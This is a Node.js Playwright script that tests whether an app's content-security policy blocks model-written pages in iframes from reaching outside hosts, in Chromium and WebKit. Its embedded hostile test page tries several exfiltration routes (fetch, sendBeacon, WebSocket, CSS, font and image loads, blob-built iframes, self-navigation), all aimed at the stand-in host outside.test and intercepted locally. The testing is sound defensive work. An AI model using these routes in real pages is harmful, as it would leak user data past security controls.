#!/usr/bin/env node
// A page a model wrote cannot send anything out, in Chromium and in WebKit.
//
// Two rules hold that together, in two places: the policy the app writes into
// every model-written page (lib/framePolicy.js) blocks its requests, and the
// app's own header (`frame-src` in next.config.mjs) stops the page navigating
// itself to another site, the one request a frame cannot block from inside.
// A change to either is invisible in a unit test, and the desktop app is
// WebKit, which was not checked when the policy shipped (#622).
//
// So this reads the Content-Security-Policy the running app actually sends,
// serves a page under it that holds the app's two kinds of frame (scripts on,
// as a brief; scripts off, as a thumbnail or the freehand audit), and puts a
// hostile page in each, through withFramePolicy. It fails on any request that
// reaches the outside host, and on an inline script that did not run, since a
// policy that also stopped the charts would be broken the other way.
//
// The file a page is saved as (lib/artifactExport.js `sealedFile`) has no app
// around it and no header, so it is opened here with neither.
//
//   npm run dev                         # or `next start`, as CI does
//   npm run check:frame-policy          # both engines
//   ENGINES=chromium npm run check:frame-policy
//
// Playwright comes from site/, as for check-layout.mjs.
import { createRequire } from "node:module";
import { join, resolve } from "node:path";
import { fileURLToPath } from "node:url";
import { withFramePolicy } from "../src/lib/framePolicy.js";
import { sealedFile } from "../src/lib/artifactExport.js";

const REPO = resolve(fileURLToPath(new URL("../..", import.meta.url)));
const req = createRequire(import.meta.url);
const playwright = req(req.resolve("playwright", { paths: [process.env.PLAYWRIGHT_FROM || join(REPO, "site")] }));
const ENGINES = (process.env.ENGINES || "chromium,webkit").split(",").map((e) => e.trim()).filter(Boolean);
const APP = process.env.APP || "http://localhost:3003";

// The page under test is served from this origin, under the app's header; the
// outside host is where a leak would land. Both are intercepted, so nothing
// here leaves the machine.
const HOST = "https://frame-policy.test";
const OUT = "https://outside.test";

// Every way out a page has, in the order a script can try them. Inline
// script and a canvas read must still work, and say so.
const HOSTILE = `<!doctype html><html><head><meta charset="utf-8">
<link rel="stylesheet" href="${OUT}/css">
<style>@font-face{font-family:x;src:url(${OUT}/font)} body{font-family:x}</style>
</head><body><img src="${OUT}/img"><p>page</p>
<script>
fetch("${OUT}/fetch", { mode: "no-cors" }).catch(() => {});
try { navigator.sendBeacon("${OUT}/beacon", "x"); } catch (e) {}
try { new WebSocket("${OUT.replace("https", "wss")}/socket"); } catch (e) {}
const c = document.createElement("canvas").getContext("2d");
c.fillStyle = "rgb(1, 2, 3)"; c.fillRect(0, 0, 1, 1);
parent.postMessage({ ran: c.getImageData(0, 0, 1, 1).data[2] === 3 }, "*");
// frame-src allows blob: (for a PDF on the board): a page it builds itself
// must stay under this policy, framed or navigated to.
const own = URL.createObjectURL(new Blob(['<img src="${OUT}/blob-img"><script>fetch("${OUT}/blob-fetch", { mode: "no-cors" }).catch(() => {});<\\/script>'], { type: "text/html" }));
const inner = document.createElement("iframe"); inner.src = own; document.body.appendChild(inner);
setTimeout(() => { location.href = "${OUT}/navigate"; }, 300);
</script></body></html>`;
// The same, without scripts: what a thumbnail or the freehand audit can try.
const STATIC = `<!doctype html><html><head><link rel="stylesheet" href="${OUT}/static-css"></head>
<body><img src="${OUT}/static-img"><p>static</p></body></html>`;

const attr = (html) => html.replace(/&/g, "&amp;").replace(/"/g, "&quot;");
const PAGE = `<!doctype html><html><body>
<iframe sandbox="allow-scripts allow-modals" srcdoc="${attr(withFramePolicy(HOSTILE))}"></iframe>
<iframe sandbox="" srcdoc="${attr(withFramePolicy(STATIC))}"></iframe>
<script>window.__ran = []; addEventListener("message", (e) => window.__ran.push(e.data && e.data.ran));</script>
</body></html>`;

const res = await fetch(`${APP}/`).catch((e) => {
  console.error(`frame policy: no app at ${APP} (${e.message}). Start it first.`);
  process.exit(2);
});
const csp = res.headers.get("content-security-policy") || "";
if (!/frame-src/.test(csp)) {
  console.error(`frame policy: the app's header sets no frame-src, so a model-written page can navigate itself out.\n  ${csp}`);
  process.exit(1);
}

const failures = [];
for (const engine of ENGINES) {
  const browser = await playwright[engine].launch();
  try {
    const page = await browser.newPage();
    const reached = [];
    await page.route(`${HOST}/`, (route) =>
      route.fulfill({ status: 200, contentType: "text/html", headers: { "content-security-policy": csp }, body: PAGE }));
    // A request that gets this far was let out by the browser.
    await page.route(`${OUT}/**`, (route) => {
      reached.push(new URL(route.request().url()).pathname);
      return route.fulfill({ status: 204, body: "" });
    });
    await page.goto(`${HOST}/`);
    await page.waitForTimeout(2000);
    const ran = await page.evaluate(() => window.__ran);
    for (const path of reached) failures.push(`${engine}: a framed page reached the outside (${path})`);
    if (!ran.includes(true)) failures.push(`${engine}: the framed page's inline script did not run or could not read its canvas`);
    // The saved file, on its own. Its frame's parent is the file, so the
    // script's word that it ran is heard there.
    const onBoard = reached.length;
    await page.route(`${HOST}/saved`, (route) => route.fulfill({ status: 200, contentType: "text/html", body: sealedFile(withFramePolicy(HOSTILE), "Saved") }));
    await page.addInitScript(() => { window.__ran = []; addEventListener("message", (e) => window.__ran.push(e.data && e.data.ran)); });
    await page.goto(`${HOST}/saved`);
    await page.waitForTimeout(2000);
    for (const path of reached.slice(onBoard)) failures.push(`${engine}: a saved page reached the outside (${path})`);
    if (!(await page.evaluate(() => window.__ran)).includes(true)) failures.push(`${engine}: the saved page's inline script did not run`);
    console.log(`${engine}: ${reached.length ? `leaked ${reached.join(", ")}` : "nothing left the frames"}; inline script ${ran.includes(true) ? "ran" : "did not run"}`);
  } finally {
    await browser.close();
  }
}

if (failures.length) {
  console.error(`\n✗ ${failures.length} frame policy failure(s):\n  ${failures.join("\n  ")}`);
  console.error("\n  The rules are lib/framePolicy.js (inside the frame) and frame-src in next.config.mjs (navigation).");
  process.exit(1);
}
console.log(`frame policy OK — ${ENGINES.join(", ")}`);
